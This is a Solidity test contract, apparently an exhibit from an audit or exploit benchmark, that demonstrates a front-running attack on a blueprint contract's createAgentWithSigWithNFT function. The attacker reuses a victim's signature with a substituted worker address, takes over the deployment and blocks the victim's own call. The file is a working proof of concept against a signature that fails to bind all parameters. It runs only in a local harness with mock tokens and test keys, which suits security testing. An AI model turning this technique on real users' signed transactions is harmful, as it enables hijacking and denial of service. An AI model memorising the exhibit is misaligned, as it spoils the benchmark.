// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L07_r2 is ExhibitHarness {
    MockERC721 internal nft;
    address internal victim;
    address internal victim2;
    address internal attacker;
    uint256 internal tokenId1 = 1;
    uint256 internal tokenId2 = 2;
    uint256 internal tokenId3 = 3;
    bytes32 internal pid1;
    bytes32 internal pid2;
    string internal proposal = "base64-proposal";
    string internal server = "https://app.crestal.network";
    bytes internal sig1;
    bytes internal sig2;

    function _sign(uint256 pk, bytes32 pid) internal view returns (bytes memory) {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, server);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _prepare() internal {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk1 = 0xA11CE;
        uint256 pk2 = 0xBEEF;
        victim = vm.addr(pk1);
        victim2 = vm.addr(pk2);
        attacker = address(0xB0B);

        nft.mint(victim, tokenId1);
        nft.mint(victim, tokenId2);
        nft.mint(victim2, tokenId3);

        pid1 = keccak256("victim-project-1");
        pid2 = keccak256("victim-project-2");

        sig1 = _sign(pk1, pid1);
        sig2 = _sign(pk2, pid2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        _prepare();

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        // Before: a fresh legitimate signed creation by another user succeeds.
        bytes memory beforeData = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            pid2,
            proposal,
            address(0),
            server,
            sig2,
            tokenId3
        );
        vm.prank(victim2);
        bool okBefore = _probe("createAgentWithSigWithNFT", address(blueprint), beforeData);
        assertTrue(okBefore, "legitimate signed creation should succeed before attack");

        // Attack: attacker front-runs the victim's signed call, substituting
        // privateWorkerAddress = attacker and consuming the signed projectId.
        vm.prank(attacker);
        bytes32 req = blueprint.createAgentWithSigWithNFT(
            pid1,
            proposal,
            attacker,
            server,
            sig1,
            tokenId1
        );

        (, address deployWorker) = blueprint.requestDeploymentStatus(req);
        assertEq(deployWorker, attacker, "attacker should become deployment worker");

        // After: the victim's intended signed call (fresh tokenId, same signed
        // projectId) now reverts because the attacker consumed the projectId.
        bytes memory afterData = abi.encodeWithSelector(
            blueprint.createAgentWithSigWithNFT.selector,
            pid1,
            proposal,
            address(0),
            server,
            sig1,
            tokenId2
        );
        vm.prank(victim);
        bool okAfter = _probe("createAgentWithSigWithNFT", address(blueprint), afterData);
        assertFalse(okAfter, "victim's intended signed call should revert after front-run");

        _impact("dos_blocked", 1);
        _impact("worker_substituted", 1);
    }
}

